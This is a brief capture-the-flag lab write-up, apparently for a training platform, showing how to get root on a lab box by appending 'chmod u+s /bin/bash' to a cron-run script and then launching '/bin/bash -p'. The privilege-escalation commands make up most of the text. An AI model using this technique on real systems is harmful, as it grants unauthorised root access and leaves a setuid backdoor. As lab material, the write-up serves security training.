# Cron Jobs Gone Wild II

## Lab Environment

In this lab environment, you will be provided with GUI access to a Kali machine. A terminal access to the target machine is provided at target.ine.local:8000, which you can access over the browser in Kali.

**Objective:** Your mission is to get a root shell on the box and retrieve the flag!

## Tools

The best tools for this lab are:

* Nmap
* Browser(Firefox)

## Writeup

```sh
sudo -l
```

<figure><img src="../../../../../.gitbook/assets/image (101).png" alt=""><figcaption></figcaption></figure>

```
grep -nri "/tmp/message" /usr
cat /usr/local/share/copy.sh
sudo /etc/init.d/cron stop
echo "chmod u+s /bin/bash" >> /usr/local/share/copy.sh
sudo /etc/init.d/cron start
/bin/bash -p
```

<figure><img src="../../../../../.gitbook/assets/image (102).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../.gitbook/assets/image (103).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../.gitbook/assets/image (104).png" alt=""><figcaption></figcaption></figure>
